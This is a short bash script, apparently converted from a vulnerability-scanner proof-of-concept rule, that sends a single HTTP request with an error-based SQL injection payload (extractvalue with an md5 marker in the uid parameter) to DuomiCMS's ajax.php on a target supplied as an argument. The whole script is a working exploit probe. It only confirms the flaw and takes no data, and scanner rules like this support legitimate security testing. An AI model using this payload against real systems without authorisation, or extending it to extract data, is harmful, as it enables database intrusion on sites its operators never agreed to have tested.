#!/bin/bash
# Converted from pocs\duomicms-sqli.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/duomiphp/ajax.php?action=addfav&id=1&uid=1%20and%20extractvalue(1,concat_ws(1,1,md5(2000000005)))"
